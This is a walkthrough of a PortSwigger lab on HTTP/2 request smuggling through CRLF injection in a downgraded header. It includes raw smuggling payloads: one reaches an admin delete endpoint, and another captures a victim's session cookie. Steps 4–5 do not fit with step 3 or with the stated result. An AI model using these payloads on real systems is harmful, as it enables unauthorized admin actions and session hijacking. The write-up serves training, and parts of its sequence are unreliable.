# Lab: HTTP/2 Request Smuggling via CRLF Injection

**Category:** HTTP Request Smuggling (Advanced / HTTP/2 downgrading)
**Difficulty:** Expert
**Lab link:** https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-crlf-injection

## Overview

HTTP/2 headers are transmitted as discrete, length-prefixed binary
fields — there's no equivalent of HTTP/1.1's `\r\n` line terminator
inside a header value, so CRLF characters are, in principle, "just data"
and shouldn't have any special meaning. This front-end, however,
downgrades HTTP/2 requests to HTTP/1.1 before forwarding them to the
back-end, by naively writing each header as a plain text line
(`name: value\r\n`). If the front-end fails to reject or strip literal
CR (`\r`) and LF (`\n`) bytes from an HTTP/2 header **value**, an attacker
can smuggle those bytes through and have them reinterpreted as real line
breaks once the request is serialized as HTTP/1.1 — injecting entirely
new header lines, or even a whole second request, into the downgraded
message.

## Vulnerability Point Identified

- **Protocol boundary:** HTTP/2 (client ↔ front-end) → HTTP/1.1 (front-end
  ↔ back-end)
- **Injection point:** Any ordinary HTTP/2 header **value** (not a
  pseudo-header) that the front-end forwards without stripping embedded
  `\r`/`\n` bytes.

## Analysis / Steps to Reproduce

1. Confirm direct access l is blocked at the front-end:
   
![alt text](screenshots/13.1.png)

![alt text](screenshots/13.2.png)

2. In Burp Repeater, open a request to the target over HTTP/2 (confirm
   via Inspector's pseudo-headers: `:method`, `:path`, `:authority`), and
   switch to the raw/Inspector editor so you can inject literal CR/LF
   bytes into a header value (the GUI editor will typically prevent this,
   but Burp's raw HTTP/2 message editor allows it).

3. Add an arbitrary, otherwise-harmless header whose value contains an
   embedded CRLF sequence followed by a complete, smuggled HTTP/1.1
   request targeting the blocked admin endpoint:
   ```
   :method: GET
   :path: /
   :authority: YOUR-LAB-ID.web-security-academy.net
   foo: bar\r\nGET /admin/delete?username=carlos HTTP/1.1\r\nHost: localhost\r\n\r\n
   ```
   When the front-end downgrades this to HTTP/1.1, it writes (roughly)
   the following onto the connection to the back-end:
   ```
   GET / HTTP/1.1
   Host: YOUR-LAB-ID.web-security-academy.net
   foo: bar
   GET /admin/delete?username=carlos HTTP/1.1
   Host: localhost


   ```
 

4. Change the body of the request to the following:

    0

    POST / HTTP/1.1
    Host: YOUR-LAB-ID.web-security-academy.net
    Cookie: session=YOUR-SESSION-COOKIE
    Content-Length: 800

    search=x

![alt text](screenshots/13.3.png)

5. Check the recent searches list. If it contains a GET request, this is the start of the victim user's request and includes their session cookie.

![alt text](screenshots/13.4.png)

## Result

The lab is solved once `carlos` is deleted via the CRLF-injection-based
HTTP/2 request smuggling attack. PortSwigger marks the lab as **Solved**.

![alt text](screenshots/13.5.png)

## Key Concepts

- **HTTP/2 doesn't eliminate CRLF injection risk — it just relocates
  it:** Because HTTP/2's binary framing has no textual line terminators,
  developers often assume CRLF injection is a non-issue in HTTP/2. That
  assumption only holds end-to-end if every hop in the chain (including
  any HTTP/2-to-HTTP/1.1 downgrade) also rejects embedded CR/LF bytes —
  a single careless downgrade implementation reintroduces the entire bug
  class.
- **A single malicious header value can smuggle an entire request:**
  Unlike the H2.TE/H2.CL labs (which rely on a framing-header mismatch),
  this technique directly writes arbitrary bytes — including full
  request lines — into the generated HTTP/1.1 message, giving very
  precise control over what the back-end parses next.
- **Front-end access controls only see what they parse, again:** As in
  the classic CL.TE/TE.CL "bypass front-end controls" labs, the
  underlying lesson repeats: a control that only inspects the outer,
  well-formed request can be completely blind to a second request hidden
  inside it.